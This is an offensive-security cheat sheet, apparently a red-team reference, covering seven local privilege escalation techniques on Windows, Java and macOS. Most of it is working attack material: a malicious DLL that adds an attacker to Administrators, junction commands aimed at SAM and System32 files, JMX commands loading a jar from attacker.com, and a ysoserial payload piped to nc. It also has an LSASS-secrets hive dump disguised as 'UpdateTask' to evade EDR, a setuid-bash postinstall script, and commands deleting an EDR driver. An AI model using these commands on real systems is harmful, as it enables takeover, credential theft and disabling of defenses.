# Local Privilege Escalation Technique Patterns

---

## 1. DLL Search Order Hijacking in Endpoint Management Agents

**P1 — SYSTEM exec from unprivileged user**

Endpoint agents run as SYSTEM + load DLLs from user-writable paths (`C:\Windows\Temp\`, `%LOCALAPPDATA%`).

```
# Procmon filter:
# Process Name is <service-executable>  Include
# Result is NAME NOT FOUND             Include
# Path ends with .dll                  Include
```

```c
#include <windows.h>
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        system("cmd.exe /c net localgroup Administrators attacker /add");
    }
    return TRUE;
}
```

Place DLL w/ expected filename in writable path → restart agent service → DLL loads as SYSTEM.

Key: check `%TEMP%`-based paths and agent cache dirs — frequently writable by low-priv users.

---

## 2. Windows RPC Caller Validation Bypass + Symlink File Deletion Chain

**P1 — SYSTEM exec via chained primitives**

VPN clients/security agents expose local RPC w/ weak caller validation → chain w/ file operation primitives.

**A: Type confusion in RPC param validation** — blank/malformed value bypasses check.

**B: Arb file delete via symlink race** — service deletes during update/cleanup; junction redirects to arbitrary file.

**C: Delete + Restore = Write primitive:**
```cmd
:: Junction redirecting service's delete target to system file
CreateMountPoint.exe C:\ProgramData\<agent>\temp C:\Windows\System32\config\SAM
```

Chain: arb file delete → delete protected system file → trigger updater to restore via privileged write → replace w/ attacker content.

Alternative: delete `wintrust.dll` from System32 → replace w/ malicious version → code signing bypass.

Tool: `symboliclink-testing-tools` (James Forshaw) — junction/symlink creation w/o `SeCreateSymbolicLinkPrivilege`.

---

## 3. TOCTOU Symlink Race in Log Rotation

**P1 — SYSTEM arb file overwrite**

SYSTEM service creates log in user-writable location; log rotation = two-step (rename + create) → race window.

```cmd
:: Point .log.1 destination at SYSTEM-protected DLL
CreateMountPoint.exe "%LOCALAPPDATA%\<app>\service.log.1" "C:\Windows\System32\target.dll"
:: When service renames service.log → service.log.1, follows symlink, overwrites target
```

Chain w/ DLL planting: overwrite SYSTEM-loaded DLL → full code exec.

---

## 4. Unauthenticated JMX MBean Exploitation

**P1 — RCE via unauthenticated management interface**

Java services expose JMX on localhost w/o auth → any local OS user connects + executes code as service account.

```bash
ss -tlnp | grep -E '5555|9999|1099'
java -jar jmxterm.jar
open localhost:5555
bean javax.management.loading:type=MLet
run addURL http://attacker.com/malicious.jar
```

Deserialization fallback:
```bash
java -jar ysoserial.jar CommonsCollections6 'id' | nc localhost 5555
```

Check service account sudo privileges → escalate to root.

---

## 5. LSA Secrets Extraction via Task Decorrelation (EDR Bypass)

**P2 — Post-compromise credential extraction**

EDRs correlate `OpenProcess(lsass) + MiniDumpWriteDump` by calling process. Decorrelation: task scheduler runs dump, offline parse on attacker machine.

```cmd
schtasks /create /SC ONCE /ST 00:00 /RU "NT AUTHORITY\SYSTEM" /TN "UpdateTask" /TR "cmd.exe /c reg save HKLM\SYSTEM C:\temp\sys.hiv && reg save HKLM\SAM C:\temp\sam.hiv && reg save HKLM\SECURITY C:\temp\sec.hiv"
schtasks /run /TN "UpdateTask"
```

```bash
secretsdump.py -system sys.hiv -sam sam.hiv -security sec.hiv LOCAL
```

**Boot key w/o SYSTEM hive dump** (encoded in registry key class names):
```bash
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa\JD"
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Skew1"
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa\GBG"
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Data"
```

---

## 6. macOS PackageKit Installer Script Privilege Escalation

**P1 — Root exec via malicious PKG**

```bash
# postinstall script runs as root:
#!/bin/zsh
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
```

```bash
# Inspect before installing:
pkgutil --expand pkg.pkg output_dir/
cat output_dir/Scripts/postinstall
cat output_dir/Scripts/preinstall
```

---

## 7. Windows SeRelabelPrivilege Abuse for Integrity Level Manipulation

**P1 — UAC bypass + EDR disabling via integrity level modification**

```powershell
whoami /priv | findstr SeRelabelPrivilege

# Lower EDR driver file to Low integrity → deletable by low-integrity processes
icacls C:\Windows\System32\drivers\edrdriver.sys /setintegritylevel Low
del C:\Windows\System32\drivers\edrdriver.sys

# Raise attacker binary to High → bypass UAC w/o consent prompt
icacls C:\temp\cmd_high.exe /setintegritylevel High
```

```cmd
:: Check Group Policy User Rights Assignments for SeRelabelPrivilege
secedit /export /cfg c:\temp\gp.cfg
findstr /i "SeRelabelPrivilege" c:\temp\gp.cfg
```

Group Policy sometimes grants `SeRelabelPrivilege` to `Users` group — check on every Windows target.

---

## Key Takeaways

1. DLL hijacking prevalent: endpoint agents/VPN clients load from `%TEMP%`/`%LOCALAPPDATA%` — always audit DLL search order w/ Procmon
2. Symlink/junction races = universal primitive: TOCTOU in log rotation, cleanup, updates exploitable via `symboliclink-testing-tools`
3. RPC interfaces need caller validation: enumerate local RPC endpoints, test for unauth access + type confusion
4. JMX = common escalation vector: scan ports 1099, 5555, 9999 on every Java host
5. EDR bypass via decorrelation: schedule on target, parse off target → defeats process-correlation detection
6. macOS PKG scripts run as root: inspect postinstall/preinstall before installing
7. SeRelabelPrivilege underestimated: check GP User Rights Assignments on every Windows target
